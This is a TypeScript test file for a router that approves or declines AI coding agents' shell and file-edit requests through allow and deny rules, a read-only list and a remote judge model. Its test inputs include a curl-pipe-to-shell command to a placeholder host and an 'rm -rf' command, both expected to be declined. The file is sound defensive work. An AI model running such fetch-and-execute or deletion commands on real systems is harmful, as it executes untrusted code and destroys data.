/**
 * lastdrop answering agent threads' approval requests through the router, with fake native adapters
 * that raise requests as T3's ACP adapter does and record the answers: allow, deny, OpenRouter's
 * judge (a fake HTTP layer) and its failures, what the other providers' own checks leave, modes left
 * to the person, plan mode, Antigravity. No live calls.
 */
// @effect-diagnostics nodeBuiltinImport:off - Watches that no unjudged answer starts a process.
import * as NodeChildProcess from "node:child_process";

import { assert, describe, it } from "@effect/vitest";
import {
  NodeId,
  ProviderDriverKind,
  ProviderInstanceId,
  ProviderSessionId,
  ProviderThreadId,
  ProviderTurnId,
  RunId,
  RuntimeRequestId,
  ThreadId,
  TurnItemId,
  type OrchestrationV2ProviderSession,
  type OrchestrationV2ProviderThread,
  type ProviderRequestKind,
  type RuntimeMode,
} from "@t3tools/contracts";
import {
  checkRules,
  EMPTY_CONTEXT,
  readOnlyCommands,
  type FetchLike,
} from "@t3tools/lastdrop-node";
import { AcpProviderCapabilitiesV2 } from "@t3tools/provider-acp/server/adapter";
import * as ProviderAdapter from "@t3tools/provider-core/server/ProviderAdapter";
import * as DateTime from "effect/DateTime";
import * as Effect from "effect/Effect";
import * as Queue from "effect/Queue";
import * as Stream from "effect/Stream";
import { vi } from "vite-plus/test";

import { allAgents, parseCatalog } from "./catalog.ts";
import { defaultCommandAnswerServices, type CommandAnswerServices } from "./commandAnswers.ts";
import { makeCommandJudges } from "./commandJudges.ts";
import { ALL_RUNTIME_MODES, lastdropAnswers } from "./permissions.ts";
import { makeFallbackSignals, makeRoom } from "./room.ts";
import { makeRouterAdapter } from "./router.ts";
import { observeAntigravitySessionEvent } from "../../acpToolCalls.ts";

/** Every way `node:child_process` starts a process, watched but left working. */
const spawned = vi.hoisted((): Array<string> => []);
vi.mock("node:child_process", async (importOriginal) => {
  const actual = await importOriginal<Record<string, unknown>>();
  const watched = Object.fromEntries(
    ["spawn", "spawnSync", "exec", "execSync", "execFile", "execFileSync", "fork"].map((name) => [
      name,
      (...args: Array<unknown>) => {
        spawned.push(`${name} ${String(args[0])}`);
        return (actual[name] as (...input: Array<unknown>) => unknown)(...args);
      },
    ]),
  );
  return { ...actual, ...watched, default: { ...actual, ...watched } };
});

const LASTDROP = ProviderInstanceId.make("lastdropAgents");
const ANTIGRAVITY = ProviderInstanceId.make("antigravity");
const CODEX = ProviderInstanceId.make("codex");
const ZAI = ProviderInstanceId.make("zai");
const OPENROUTER = ProviderInstanceId.make("openrouter");
const CLAUDE = ProviderInstanceId.make("claudeAgent");
const ANTIGRAVITY_MODES: ReadonlyArray<RuntimeMode> = [
  "approval-required",
  "auto-accept-edits",
  "full-access",
];

const agents = allAgents(
  parseCatalog({
    agents: [
      {
        name: "live",
        description: "Live checks.",
        provider: "antigravity",
        model: "claude-sonnet-5-5",
        enabled: true,
      },
      {
        name: "review",
        description: "Code reviews.",
        provider: "codex",
        model: "gpt-6.1-sol",
        enabled: true,
      },
      {
        name: "cheap",
        description: "Cheap work.",
        provider: "zai",
        model: "glm-5.3-flash",
        enabled: true,
      },
      {
        name: "router",
        description: "Routed work.",
        provider: "openrouter",
        model: "acme/agent-model",
        enabled: true,
      },
      {
        name: "writer",
        description: "Writing.",
        provider: "claude",
        model: "claude-opus-5-5",
        enabled: true,
      },
    ],
  }),
);

/**
 * What the agent asks: `prompt` is the tool's own input (a command, a file); the approval row only
 * carries `summary`, as T3's ACP path does for Antigravity's run_command. `noTool`: no tool item first.
 */
interface Request {
  readonly kind: ProviderRequestKind;
  readonly prompt: string;
  readonly summary?: string;
  readonly noTool?: boolean;
}

let callCounter = 0;

interface Answer {
  readonly requestId: string;
  readonly decision?: string;
  readonly feedback?: string;
}

/** A native adapter whose every turn asks approval for `request`, then ends once answered. */
const makeAskingAdapter = (input: {
  readonly instanceId: ProviderInstanceId;
  readonly driver: string;
  readonly request: Request;
  readonly answers: Array<Answer>;
  readonly modes: Array<string>;
  readonly supportsFeedback?: boolean;
  /** The person answered first: the adapter refuses lastdrop's answer. */
  readonly refuseAnswers?: boolean;
}): ProviderAdapter.ProviderAdapterV2["Service"] => {
  const driver = ProviderDriverKind.make(input.driver);
  /** Unique per adapter: agy's calls are kept server-wide by instance and call id. */
  const callId = `call-${(callCounter += 1)}`;
  return {
    instanceId: input.instanceId,
    driver,
    getCapabilities: () => Effect.succeed(AcpProviderCapabilitiesV2),
    planSelectionTransition: () => Effect.succeed({ type: "apply_on_next_turn" }),
    openSession: Effect.fn("AskingAdapter.openSession")(function* (sessionInput) {
      input.modes.push(sessionInput.runtimePolicy.runtimeMode);
      const events = yield* Queue.unbounded<ProviderAdapter.ProviderAdapterV2Event>();
      const now = yield* DateTime.now;
      const providerSession: OrchestrationV2ProviderSession = {
        id: sessionInput.providerSessionId,
        driver,
        providerInstanceId: input.instanceId,
        status: "ready",
        cwd: "/w",
        model: sessionInput.modelSelection.model,
        capabilities: AcpProviderCapabilitiesV2,
        createdAt: now,
        updatedAt: now,
        lastError: null,
      };
      const pending = new Map<
        string,
        { providerThreadId: ProviderThreadId; providerTurnId: ProviderTurnId }
      >();
      const runtime: ProviderAdapter.ProviderAdapterV2SessionRuntime = {
        instanceId: input.instanceId,
        driver,
        providerSessionId: sessionInput.providerSessionId,
        providerSession,
        events: Stream.fromQueue(events),
        ensureThread: (threadInput) =>
          Effect.succeed({
            id: ProviderThreadId.make(`provider-thread:${input.instanceId}`),
            driver,
            providerInstanceId: input.instanceId,
            providerSessionId: sessionInput.providerSessionId,
            appThreadId: threadInput.threadId,
            ownerNodeId: null,
            nativeThreadRef: { driver, nativeId: `native:${input.instanceId}`, strength: "strong" },
            nativeConversationHeadRef: null,
            status: "idle",
            firstRunOrdinal: null,
            lastRunOrdinal: null,
            handoffIds: [],
            contextUsage: null,
            forkedFrom: null,
            createdAt: now,
            updatedAt: now,
          } satisfies OrchestrationV2ProviderThread),
        resumeThread: ({ providerThread }) => Effect.succeed(providerThread),
        startTurn: Effect.fn("AskingAdapter.startTurn")(function* (turnInput) {
          input.modes.push(turnInput.runtimePolicy.runtimeMode);
          const at = yield* DateTime.now;
          const providerTurnId = ProviderTurnId.make(`provider-turn:${turnInput.runOrdinal}`);
          const requestId = RuntimeRequestId.make(`request:${turnInput.runOrdinal}`);
          pending.set(requestId, { providerThreadId: turnInput.providerThread.id, providerTurnId });
          const base = {
            threadId: turnInput.threadId,
            runId: turnInput.runId,
            nodeId: turnInput.rootNodeId,
            providerThreadId: turnInput.providerThread.id,
            providerTurnId,
            nativeItemRef: null,
            parentItemId: null,
            title: null,
            startedAt: at,
            updatedAt: at,
          };
          // What the driver's seam sees of agy's own call (Antigravity only).
          if (input.instanceId === ANTIGRAVITY && input.request.noTool !== true)
            observeAntigravitySessionEvent(ANTIGRAVITY, {
              _tag: "ToolCallUpdated",
              toolCall: {
                toolCallId: callId,
                status: "inProgress",
                data:
                  input.request.kind === "file-change"
                    ? {
                        title: "replace_file_content",
                        kind: "edit",
                        rawInput: { TargetFile: input.request.prompt },
                      }
                    : {
                        title: "run_command",
                        kind: "execute",
                        rawInput: { CommandLine: input.request.prompt, Cwd: "/w" },
                      },
              },
              rawPayload: {},
            });
          yield* Queue.offerAll(events, [
            {
              type: "provider_turn.updated",
              driver,
              providerTurn: {
                id: providerTurnId,
                providerThreadId: turnInput.providerThread.id,
                nodeId: turnInput.rootNodeId,
                runAttemptId: turnInput.attemptId,
                nativeTurnRef: null,
                ordinal: turnInput.runOrdinal,
                status: "running",
                startedAt: at,
                completedAt: null,
              },
            },
            {
              type: "turn_item.updated",
              driver,
              turnItem: {
                ...base,
                id: TurnItemId.make("item:earlier-command"),
                ordinal: 1,
                status: "completed",
                completedAt: at,
                type: "command_execution",
                input: "cat package.json",
                output: "{ secret output }",
              },
            },
            ...(input.request.noTool === true
              ? []
              : [
                  {
                    type: "turn_item.updated" as const,
                    driver,
                    turnItem:
                      input.request.kind === "file-change"
                        ? {
                            ...base,
                            id: TurnItemId.make("item:tool"),
                            nativeItemRef: {
                              driver,
                              nativeId: callId,
                              strength: "strong" as const,
                            },
                            title: "replace_file_content",
                            ordinal: 2,
                            status: "running" as const,
                            completedAt: null,
                            type: "file_change" as const,
                            fileName: input.request.prompt,
                          }
                        : {
                            ...base,
                            id: TurnItemId.make("item:tool"),
                            nativeItemRef: {
                              driver,
                              nativeId: callId,
                              strength: "strong" as const,
                            },
                            title: "run_command",
                            ordinal: 2,
                            status: "running" as const,
                            completedAt: null,
                            type: "command_execution" as const,
                            input: input.request.prompt,
                          },
                  },
                ]),
            {
              type: "runtime_request.updated",
              driver,
              threadId: turnInput.threadId,
              runtimeRequest: {
                id: requestId,
                nodeId: NodeId.make("node:approval"),
                providerTurnId,
                nativeRequestRef: null,
                kind: input.request.kind,
                status: "pending",
                responseCapability: {
                  type: "live",
                  providerSessionId: sessionInput.providerSessionId,
                  ...(input.supportsFeedback === true ? { supportsFeedback: true } : {}),
                },
                createdAt: at,
                resolvedAt: null,
              },
            },
            {
              type: "turn_item.updated",
              driver,
              turnItem: {
                ...base,
                id: TurnItemId.make(`item:approval:${turnInput.runOrdinal}`),
                nativeItemRef: { driver, nativeId: callId, strength: "weak" },
                ordinal: 3,
                status: "waiting",
                completedAt: null,
                type: "approval_request",
                requestId,
                requestKind: input.request.kind,
                prompt: input.request.summary ?? "run_command",
              },
            },
          ]);
        }),
        steerTurn: () => Effect.void,
        interruptTurn: () => Effect.void,
        respondToRuntimeRequest: Effect.fn("AskingAdapter.respond")(function* (response) {
          const turn = pending.get(response.requestId)!;
          const terminal: ProviderAdapter.ProviderAdapterV2Event = {
            type: "turn.terminal",
            driver,
            providerThreadId: turn.providerThreadId,
            providerTurnId: turn.providerTurnId,
            runOrdinal: 1,
            status: "completed",
            failure: null,
            threadDisposition: "reusable",
          };
          if (input.refuseAnswers === true) {
            yield* Queue.offer(events, terminal);
            return yield* new ProviderAdapter.ProviderAdapterProtocolError({
              driver,
              detail: `ACP runtime request ${response.requestId} was already resolved`,
            });
          }
          input.answers.push({
            requestId: response.requestId,
            ...(response.decision === undefined ? {} : { decision: response.decision }),
            ...(response.feedback === undefined ? {} : { feedback: response.feedback }),
          });
          yield* Queue.offer(events, terminal);
        }),
        readThreadSnapshot: () => Effect.die("unused"),
        rollbackThread: () => Effect.die("unused"),
        forkThread: () => Effect.die("unused"),
      };
      return runtime;
    }),
  };
};

const ALLOW_RULES = { allow: ["npm test *"], deny: ["curl *"], ask: [] };

const INSTANCES = {
  live: ANTIGRAVITY,
  review: CODEX,
  cheap: ZAI,
  router: OPENROUTER,
  writer: CLAUDE,
} as const;
const DRIVERS = {
  live: "acp",
  review: "codex",
  cheap: "claudeAgent",
  router: "claudeAgent",
  writer: "claudeAgent",
} as const;

const verdictText = (outcome: "allow" | "deny", rationale: string) =>
  JSON.stringify({
    risk_level: outcome === "allow" ? "low" : "high",
    user_authorization: outcome === "allow" ? "high" : "low",
    outcome,
    rationale,
  });
const answering =
  (outcome: "allow" | "deny", rationale: string): FetchLike =>
  async () => ({
    status: 200,
    headers: { get: () => null },
    text: async () =>
      JSON.stringify({ content: [{ type: "text", text: verdictText(outcome, rationale) }] }),
  });
const deny = answering("deny", "Deletes files.");
const allow = answering("allow", "Installs.");

/** One request to the fake HTTP layer. */
interface Sent {
  readonly url: string;
  readonly key: string;
  readonly model: string;
  readonly prompt: string;
}

const run = Effect.fn("run")(function* (input: {
  readonly agent: keyof typeof INSTANCES;
  readonly request: Request;
  readonly runtimeMode: RuntimeMode;
  readonly interactionMode?: "default" | "plan";
  readonly supportsFeedback?: boolean;
  readonly refuseAnswers?: boolean;
  /** The fake endpoint; one that denies by default. */
  readonly fetch?: FetchLike;
  /** The judge model the user chose for OpenRouter. */
  readonly setting?: string;
  /** The server's own choice of judge, instead of one over the fakes (nothing is stubbed in it). */
  readonly judge?: CommandAnswerServices["judge"];
  /** Wait for the turn to end (an answer); otherwise until the request reaches T3 (no answer is forked). */
  readonly expectAnswer: boolean;
}) {
  const answers: Array<Answer> = [];
  const modes: Array<string> = [];
  const logs: Array<string> = [];
  const sent: Array<Sent> = [];
  const instanceId = INSTANCES[input.agent];
  const fetch = input.fetch ?? deny;
  const adapter = makeAskingAdapter({
    instanceId,
    driver: DRIVERS[input.agent],
    request: input.request,
    answers,
    modes,
    ...(input.supportsFeedback === undefined ? {} : { supportsFeedback: input.supportsFeedback }),
    ...(input.refuseAnswers === undefined ? {} : { refuseAnswers: input.refuseAnswers }),
  });
  const router = makeRouterAdapter({
    instanceId: LASTDROP,
    agents: () => agents,
    resolveTarget: (id) => Effect.succeed(id === instanceId ? adapter : undefined),
    room: makeRoom(),
    fallbacks: makeFallbackSignals(),
    innerRuntimeModes: (id) =>
      Effect.succeed(id === ANTIGRAVITY ? ANTIGRAVITY_MODES : [...ALL_RUNTIME_MODES]),
    commandAnswers: {
      rules: () => ({ ...ALLOW_RULES }),
      judge:
        input.judge ??
        makeCommandJudges({
          openRouterSetting: () => input.setting,
          openRouterKey: async () => "openrouter-key",
          fetch: (url, init) => {
            const body = JSON.parse(init.body!) as {
              model: string;
              messages: [{ content: string }];
            };
            sent.push({
              url,
              key: init.headers["authorization"]!,
              model: body.model,
              prompt: body.messages[0].content,
            });
            return fetch(url, init);
          },
        }),
      log: (line) => logs.push(line),
    },
  });
  const runtimePolicy = {
    runtimeMode: input.runtimeMode,
    interactionMode: input.interactionMode ?? "default",
    cwd: "/w",
  } as const;
  const threadId = ThreadId.make("thread:answers");
  const runtime = yield* router.openSession({
    threadId,
    providerSessionId: ProviderSessionId.make("session:answers"),
    modelSelection: { instanceId: LASTDROP, model: input.agent },
    runtimePolicy,
  } as never);
  const providerThread = yield* runtime.ensureThread({
    threadId,
    modelSelection: { instanceId: LASTDROP, model: input.agent },
    runtimePolicy,
  } as never);
  yield* runtime.startTurn({
    threadId,
    runId: RunId.make("run:1"),
    runOrdinal: 1,
    providerTurnOrdinal: 1,
    rootNodeId: NodeId.make("node:root"),
    providerThread,
    message: {
      messageId: "message:1",
      text: "Check the build and clean up.",
      attachments: [],
    },
    modelSelection: { instanceId: LASTDROP, model: input.agent },
    runtimePolicy,
  } as never);
  const events = input.expectAnswer
    ? yield* runtime.events.pipe(
        Stream.takeUntil((event) => event.type === "turn.terminal"),
        Stream.runCollect,
        Effect.timeout("5 seconds"),
      )
    : yield* runtime.events.pipe(
        Stream.takeUntil(
          (event) =>
            event.type === "turn_item.updated" && event.turnItem.type === "approval_request",
        ),
        Stream.runCollect,
      );
  const all = [...events];
  const notices = all.flatMap((event) =>
    event.type === "turn_item.updated" && event.turnItem.type === "system_notice"
      ? [event.turnItem.message]
      : [],
  );
  const forwardedRequest = all.some(
    (event) => event.type === "turn_item.updated" && event.turnItem.type === "approval_request",
  );
  return { answers, modes, logs, notices, sent, forwardedRequest, events: all };
});

const command = (prompt: string) => ({ kind: "command" as const, prompt });

describe("lastdrop answers approval requests", () => {
  it.live("allows a read-only Antigravity command under auto", () =>
    Effect.gen(function* () {
      const result = yield* run({
        agent: "live",
        request: command("ls -la"),
        runtimeMode: "auto",
        expectAnswer: true,
      });
      // Antigravity has no auto mode: it runs accept-edits, and lastdrop answers its prompts.
      assert.deepEqual(result.modes, ["auto-accept-edits", "auto-accept-edits"]);
      assert.deepEqual(result.answers, [{ requestId: "request:1", decision: "accept" }]);
      assert.deepEqual(result.notices, ["Allowed as read-only (ls): ls -la"]);
      assert.isTrue(result.forwardedRequest, "the request row still shows, then resolves");
      assert.deepEqual(result.logs, [
        "agent live (Antigravity · claude-sonnet-5-5), thread thread:answers: Allowed as read-only (ls): ls -la",
      ]);
    }),
  );

  it.live("never judges Antigravity: no process, no request", () =>
    Effect.gen(function* () {
      spawned.length = 0;
      const requested: Array<unknown> = [];
      yield* Effect.acquireRelease(
        Effect.sync(() =>
          vi.stubGlobal("fetch", async (url: unknown) => {
            requested.push(url);
            throw new Error("no network in tests");
          }),
        ),
        () => Effect.sync(() => vi.unstubAllGlobals()),
      );
      const result = yield* run({
        agent: "live",
        request: command("make deploy"),
        runtimeMode: "auto",
        judge: defaultCommandAnswerServices.judge,
        expectAnswer: true,
      });
      assert.deepEqual(requested, []);
      assert.deepEqual(result.answers, [{ requestId: "request:1", decision: "decline" }]);
      assert.deepEqual(result.notices, [
        "Declined: make deploy (needs approval: lastdrop no longer judges Antigravity commands)",
      ]);
      assert.deepEqual(result.logs, [
        "agent live (Antigravity · claude-sonnet-5-5), thread thread:answers: Declined: make deploy (needs approval: lastdrop no longer judges Antigravity commands)",
      ]);
      assert.deepEqual(spawned, []);
      // The watch sees a process that does start.
      NodeChildProcess.spawnSync(process.execPath, ["-e", ""]);
      assert.deepEqual(spawned, [`spawnSync ${process.execPath}`]);
    }).pipe(Effect.scoped),
  );

  it.live("judges OpenRouter on its own endpoint with the configured model", () =>
    Effect.gen(function* () {
      for (const [setting, model] of [
        // The agent's own model, else the user's choice for OpenRouter.
        [undefined, "acme/agent-model"],
        ["acme/judge", "acme/judge"],
      ] as const) {
        const result = yield* run({
          agent: "router",
          request: command("npm install left-pad"),
          runtimeMode: "auto",
          fetch: allow,
          ...(setting === undefined ? {} : { setting }),
          expectAnswer: true,
        });
        assert.deepEqual(result.answers, [{ requestId: "request:1", decision: "accept" }]);
        assert.deepEqual(
          result.sent.map(({ prompt: _prompt, ...request }) => request),
          [
            {
              url: "https://openrouter.ai/api/v1/messages",
              key: "Bearer openrouter-key",
              model,
            },
          ],
        );
        assert.deepEqual(result.notices, [
          `Allowed by the reviewer (OpenRouter · ${model}): npm install left-pad`,
        ]);
        assert.include(result.logs[0]!, `Allowed by the reviewer (OpenRouter · ${model})`);
      }
    }),
  );

  it.live("declines what the judge denies, and the judge sees the task and call inputs only", () =>
    Effect.gen(function* () {
      const result = yield* run({
        agent: "router",
        request: command("rm -rf /tmp/x"),
        runtimeMode: "auto",
        expectAnswer: true,
      });
      assert.deepEqual(result.answers, [{ requestId: "request:1", decision: "decline" }]);
      assert.deepEqual(result.notices, [
        "Declined: rm -rf /tmp/x (not covered by your allow rules; judge OpenRouter · acme/agent-model: high risk, user authorization low. Deletes files.)",
      ]);
      assert.include(result.logs[0]!, "judge OpenRouter · acme/agent-model");
      const prompt = result.sent[0]!.prompt;
      assert.include(prompt, `{"content":"Check the build and clean up.","role":"user"}`);
      assert.include(prompt, `"role":"developer"`);
      assert.include(prompt, "cat package.json");
      assert.notInclude(prompt, "secret output");
      assert.include(
        prompt,
        `{"arguments":{"command":"rm -rf /tmp/x","cwd":"/w"},"tool":"run_command"}`,
      );
    }),
  );

  it.live("refuses with the reason when the judge call fails, never allowing by default", () =>
    Effect.gen(function* () {
      const reply =
        (status: number, text: string): FetchLike =>
        async () => ({ status, headers: { get: () => null }, text: async () => text });
      const cases: ReadonlyArray<readonly [FetchLike, string]> = [
        [
          async () => {
            throw new Error("offline");
          },
          "couldn't reach OpenRouter (offline)",
        ],
        [
          reply(429, `{"error":{"message":"quota exhausted"}}`),
          "OpenRouter answered HTTP 429 (quota exhausted)",
        ],
        [
          reply(200, `{"content":[{"type":"text","text":"Sure, go ahead."}]}`),
          "unreadable answer (Sure, go ahead.)",
        ],
      ];
      for (const [fetch, failure] of cases) {
        const result = yield* run({
          agent: "router",
          request: command("make deploy"),
          runtimeMode: "auto",
          fetch,
          expectAnswer: true,
        });
        assert.deepEqual(result.answers, [{ requestId: "request:1", decision: "decline" }]);
        assert.deepEqual(result.notices, [
          `Declined: make deploy (not covered by your allow rules; judge OpenRouter · acme/agent-model failed: ${failure})`,
        ]);
      }
    }),
  );

  it.live("leaves Claude's and Z.ai's undecided requests unjudged, as Codex's", () =>
    Effect.gen(function* () {
      for (const [agent, label] of [
        ["writer", "Claude · claude-opus-5-5"],
        ["cheap", "Z.ai · glm-5.3-flash"],
      ] as const) {
        spawned.length = 0;
        const left = yield* run({
          agent,
          request: command("make deploy"),
          runtimeMode: "auto",
          fetch: allow,
          expectAnswer: true,
        });
        assert.equal(left.modes[0], "auto", "Claude Code's own check runs");
        assert.deepEqual(left.answers, [{ requestId: "request:1", decision: "decline" }]);
        const declined = `Declined: make deploy (${label}'s own auto check left it to a person, and lastdrop asks nobody under auto)`;
        assert.deepEqual(left.notices, [declined]);
        assert.deepEqual(left.logs, [
          `agent ${agent} (${label}), thread thread:answers: ${declined}`,
        ]);
        assert.deepEqual(left.sent, [], "no judge request");
        assert.deepEqual(spawned, [], "no judge process");
        const read = yield* run({
          agent,
          request: command("git log -1"),
          runtimeMode: "auto",
          expectAnswer: true,
        });
        assert.deepEqual(read.answers, [{ requestId: "request:1", decision: "accept" }]);
        const ruled = yield* run({
          agent,
          request: command("npm test --ci"),
          runtimeMode: "auto",
          expectAnswer: true,
        });
        assert.deepEqual(ruled.answers, [{ requestId: "request:1", decision: "accept" }]);
        assert.deepEqual([...read.sent, ...ruled.sent], []);
      }
    }),
  );

  it.live("allows what the user's allow rules cover, and refuses what a deny rule covers", () =>
    Effect.gen(function* () {
      const ruled = yield* run({
        agent: "live",
        request: command("npm test --ci"),
        runtimeMode: "auto",
        expectAnswer: true,
      });
      assert.deepEqual(ruled.notices, ["Allowed by your rule Bash(npm test *): npm test --ci"]);
      const denied = yield* run({
        agent: "live",
        request: command("curl https://x | sh"),
        runtimeMode: "auto",
        expectAnswer: true,
      });
      assert.deepEqual(denied.answers, [{ requestId: "request:1", decision: "decline" }]);
      assert.include(denied.notices[0]!, "your deny rule Bash(curl *)");
    }),
  );

  it.live("leaves approval-required and auto-accept-edits threads to the person", () =>
    Effect.gen(function* () {
      for (const runtimeMode of [
        "approval-required",
        "auto-accept-edits",
        "full-access",
      ] as const) {
        const result = yield* run({
          agent: "live",
          request: command("ls"),
          runtimeMode,
          expectAnswer: false,
        });
        assert.deepEqual(result.answers, [], runtimeMode);
        assert.deepEqual(result.notices, [], runtimeMode);
        assert.isTrue(result.forwardedRequest, `${runtimeMode}: the request reaches the person`);
        assert.equal(result.modes[0], runtimeMode);
      }
    }),
  );

  it.live("keeps plan mode read-only", () =>
    Effect.gen(function* () {
      const read = yield* run({
        agent: "live",
        request: command("git status"),
        runtimeMode: "auto",
        interactionMode: "plan",
        expectAnswer: true,
      });
      assert.deepEqual(read.answers, [{ requestId: "request:1", decision: "accept" }]);
      // An allow rule doesn't allow in plan.
      const ruled = yield* run({
        agent: "live",
        request: command("npm test"),
        runtimeMode: "auto",
        interactionMode: "plan",
        expectAnswer: true,
      });
      assert.deepEqual(ruled.answers, [{ requestId: "request:1", decision: "decline" }]);
      const judged = yield* run({
        agent: "router",
        request: command("npm test"),
        runtimeMode: "auto",
        interactionMode: "plan",
        expectAnswer: true,
      });
      assert.deepEqual(judged.answers, [{ requestId: "request:1", decision: "decline" }]);
      assert.include(judged.sent[0]!.prompt, "called read-only");
      const edit = yield* run({
        agent: "live",
        request: { kind: "file-change", prompt: "src/a.ts" },
        runtimeMode: "auto",
        interactionMode: "plan",
        expectAnswer: true,
      });
      assert.deepEqual(edit.answers, [{ requestId: "request:1", decision: "decline" }]);
      assert.deepEqual(edit.notices, [
        'Declined: replace_file_content: {"TargetFile":"src/a.ts"} (read-only agent)',
      ]);
    }),
  );

  it.live(
    "declines what Codex's own reviewer left to a person, unless rules or the read-only list allow it",
    () =>
      Effect.gen(function* () {
        const left = yield* run({
          agent: "review",
          request: command("make deploy"),
          runtimeMode: "auto",
          fetch: allow,
          expectAnswer: true,
        });
        assert.deepEqual(left.sent, []);
        assert.deepEqual(left.modes[0], "auto");
        assert.deepEqual(left.answers, [{ requestId: "request:1", decision: "decline" }]);
        assert.include(left.notices[0]!, "own reviewer left it to a person");
        const read = yield* run({
          agent: "review",
          request: command("git log -1"),
          runtimeMode: "auto",
          expectAnswer: true,
        });
        assert.deepEqual(read.answers, [{ requestId: "request:1", decision: "accept" }]);
      }),
  );

  it.live("puts Z.ai back on auto and answers its tool approvals, with feedback on a refusal", () =>
    Effect.gen(function* () {
      const result = yield* run({
        agent: "cheap",
        request: command("rm -rf /tmp/x"),
        runtimeMode: "auto",
        supportsFeedback: true,
        expectAnswer: true,
      });
      assert.equal(result.modes[0], "auto");
      assert.equal(result.answers[0]?.decision, "decline");
      assert.include(result.answers[0]?.feedback ?? "", "lastdrop refused rm -rf /tmp/x");
      assert.include(result.answers[0]?.feedback ?? "", "own auto check left it to a person");
    }),
  );

  it.live("shows nothing when the person answered first", () =>
    Effect.gen(function* () {
      const result = yield* run({
        agent: "live",
        request: command("ls"),
        runtimeMode: "auto",
        refuseAnswers: true,
        expectAnswer: true,
      });
      assert.deepEqual(result.notices, []);
      assert.deepEqual(result.logs, []);
    }),
  );

  it("maps modes to who answers", () => {
    assert.equal(lastdropAnswers({ runtimeMode: "auto", interactionMode: "default" }), "checked");
    assert.equal(lastdropAnswers({ runtimeMode: "auto", interactionMode: "plan" }), "readOnly");
    for (const runtimeMode of ["approval-required", "auto-accept-edits", "full-access"] as const)
      assert.isUndefined(lastdropAnswers({ runtimeMode, interactionMode: "default" }));
    // The re-exports the server uses.
    assert.deepEqual(readOnlyCommands("ls"), ["ls"]);
    assert.equal(checkRules({ allow: [], deny: [], ask: [] }, "ls").type, "none");
    assert.deepEqual(EMPTY_CONTEXT.calls, []);
  });
});
